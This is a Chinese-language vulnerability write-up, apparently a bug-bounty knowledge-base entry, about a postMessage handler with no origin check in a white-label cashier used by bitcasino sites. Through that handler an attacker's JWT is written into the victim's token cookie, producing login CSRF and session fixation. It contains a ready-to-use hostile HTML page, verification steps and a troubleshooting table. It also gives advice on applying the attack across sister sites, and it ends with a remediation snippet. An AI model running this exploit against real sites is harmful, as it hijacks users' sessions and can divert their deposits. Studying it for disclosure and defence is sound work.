# bitcasino 白标收银台 postMessage 无 origin 校验 → setConfigs 写 token cookie → 登录 CSRF / 会话固定

> 归类：auth-bypass（missing-origin-check / login-CSRF / session-fixation）
> 与 KB 692 同根：同一个收银台收包器、同一个 `setConfigs` 分支。差异在于**写入的键与利用方向**：
> - KB 692：写 `preview_gateway` → 页面把**受害者** Bearer 外带到收集端 → 窃取会话（攻击者拿受害者身份）。
> - 本条：写 `token` → 页面把**攻击者** JWT 当成本人身份发请求 → 会话固定（受害者之后的操作用攻击者身份结算）。
> 同族下游可参考 KB 514（preview_gateway 端点覆盖）。

## 1. 一句话

目标域内执行的收银台微前端注册了**不校验 `event.origin` / `event.source`** 的 `message` 收包器；`setConfigs` 分支把 payload 里**任意键**用 js-cookie `h.set(k,v)`（`path=/`、无 domain、非 HttpOnly）写进当前域。敌意页面只要受害者点一次按钮并保持弹窗，即可写入 `token=<验证者自己的 JWT>`；该页客户端随后从 `getCookie('token')` 取 token 拼 `Authorization: Bearer`，服务端按新身份应答 —— 受害者会话被固定为验证者账号（登录 CSRF）。

## 2. 入口与组件

- 入口：`https://<host>/zh?c=deposit`（`?c=deposit` 自动拉起收银台微前端）
- 脚本体：`https://cashier88.io/dist/manifest.json` → `/dist/assets/index-<hash>.js`，**在目标站源内执行**（能写目标域 cookie 的前提）
- 收包器（静态确认，精简）：

```js
window.addEventListener("message", sk);
// sk = ({data:e}) => {
//   let {message:t, payload:n} = e;
//   switch (t) {
//     case `setConfigs`: {
//       let e2 = window?.Cashier ?? {};
//       window.Cashier = { ...e2, ...n };
//       Object.keys(n).forEach(k => h.set(k, n[k]));   // js-cookie，无白名单
//       window.renderCashier();
//     }
//   }
// }
```

全程没有 `event.origin` 比较，也没有 `event.source` 校验。

## 3. 前置条件

1. 受害者在目标站已登录（浏览器存在**非 HttpOnly** 的 `token` cookie，例如 `domain=.bitcasino9.io path=/ SameSite=Lax`）。
2. 验证者自持任意**自己的**有效账号 JWT（该白标支持匿名注册，无 captcha/邮箱验证；见 KB 507）。这个 JWT 就是被注入的身份。
3. 一次真实用户手势（`window.open` 需要 user activation；目标 `X-Frame-Options: SAMEORIGIN`，iframe 路径不可用）。
4. 收银台被 `?c=deposit` 拉起后收包器才活动，投递需持续若干秒。

## 4. 敌意页（最小可用）

```html
<!doctype html>
<meta charset="utf-8">
<button id="go">go</button>
<script>
const TARGET = 'https://<host>/zh?c=deposit';
const ATTACKER_JWT = '<A 的 JWT>';   // 验证者自己的账号 token
let p = null;

document.getElementById('go').onclick = () => {
  p = window.open(TARGET, 'v');      // 必须真实点击，否则被弹窗拦截
  const t = setInterval(() => {
    try { p.postMessage({ message: 'setConfigs', payload: { token: ATTACKER_JWT } }, '*'); } catch (e) {}
  }, 1000);
  setTimeout(() => clearInterval(t), 30000);
};
</script>
```

要点：
- `targetOrigin` 用 `'*'`（或目标 origin），不要写验证者 origin。
- 不需要重载即可生效：页面自身下一次 GraphQL 请求就带新 Bearer（实测约 2s）。
- 注入的是 `token` 键，不是 `preview_gateway`；两者都在同一个 `h.set` 循环里。

## 5. 判据（三条全过才成立）

**A. 写入原语**
浏览器 cookie jar 出现：

```
token = <A 的 JWT>
domain=<host>  path=/  httpOnly=false  SameSite=Lax   (host-only)
```

且 `window.Cashier` 含注入键。**任意键都被接受** → 无配置白名单（可另注入一个随机键作旁证）。

**B. 身份切换发生在受害者页面自身请求上**
该目标页后续 `POST /graphql` 的请求头：

```
Authorization: Bearer <A 的 JWT>
Origin: https://<host>
```

服务端 200，按 A 返回 `userManagement.user.id / email`、`kyc.getUserStatus.externalId` 等 A 的资料；而该浏览器此前的登录态是 B。

**C. 阴性对照（排除服务端直接采信 Cookie）**

```bash
curl -sS https://<host>/graphql \
  -H 'content-type: application/json' -H 'Origin: https://<host>' \
  -H 'Cookie: token=<A 或 B>' \
  -d '{"query":"query { userManagement { currentUser { id username } } }"}'
# 期望：{"data":{"userManagement":{"currentUser":null}}}
```

若这里返回了用户数据，说明另有服务端漏洞，报道方向要改；客户端 `getCookie('token') → Authorization` 才是本条的利用链。

## 6. 影响边界与未钉死的点

- 成立的影响：**当前页会话被切换为验证者账号**（登录 CSRF / 会话固定）。可被用于让受害者的充值/操作落到验证者账户（业务侧取决于入金流程是否绑定当前会话身份）。
- **跨重载持久性未钉死**：受害者原有 `domain=.host` 的 token 与新写入的 host-only token 并存，重载后服务端/客户端对两枚 token 的选取不一致。结论只写“页内会话被切换”，不要夸大为稳定持久接管。
- `';domain='` 属性注入未成功（js-cookie 会编码），不要当 cookie tossing 用。
- 本条未证明读/改受害者的余额或流水；那是相反方向（KB 692/514）。

## 7. 失败常见原因

| 现象 | 原因 |
|---|---|
| cookie 没出现 | 收银台未挂载（URL 缺 `?c=deposit`）或弹窗被拦（无 user activation） |
| cookie 出现但请求仍用旧身份 | 注入的是别的键；或页面 GraphQL client 已缓存 token（重载一次） |
| 页面自身请求没变 | 注入的 JWT 无效 / 过期 |
| `window.open` 返回 null | 弹窗拦截；必须真实点击，不能自动执行 |
| https 页连 `http://127.0.0.1` 失败 | mixed-content / local-network-access；加 `--allow-insecure-localhost --ignore-certificate-errors` 或用公网 HTTPS |
| curl 直连目标 TLS EOF / 403 | Cloudflare 前置；本链必须用真实浏览器（可经平台代理），别用 curl 判否 |
| 以为写 cookie 就能直接读数据 | 服务端不采信 Cookie：不带 Authorization 恒回 `currentUser:null` |

## 8. 白标复用

- 收银台由同一 CDN bundle 注入，`bitcasino.io` / `bitcasino9.io` / `bitcasinovip.io` 等换皮站大概率共用同一监听器与 `h.set` 逻辑。
- 逐站确认两点即可套用：① 收银台脚本是否在目标源内执行；② 客户端是否 `getCookie('token')` 拼 `Authorization`（cookie 名可能不同，需在主 chunk 里 grep）。
- 批量价值：一个通用投递面（无 origin 校验的 setConfigs）可同时对整片白标站生效。

## 9. 修复要点

```js
window.addEventListener('message', (e) => {
  if (e.origin !== 'https://<own origin>') return;        // 必须
  if (e.source !== expectedPopup) return;                 // 建议
  const allow = ['SiteName', 'SiteTheme', 'SiteColorScheme'];
  allow.forEach(k => { if (k in e.data.payload) h.set(k, e.data.payload[k]); });
  // 禁止 Object.keys(payload).forEach(h.set) —— 尤其禁止 token / endpoint 类键
});
```

同时把会话 token 迁到 HttpOnly + SameSite 严格 cookie / 服务端会话，客户端不再从可写 cookie 取身份。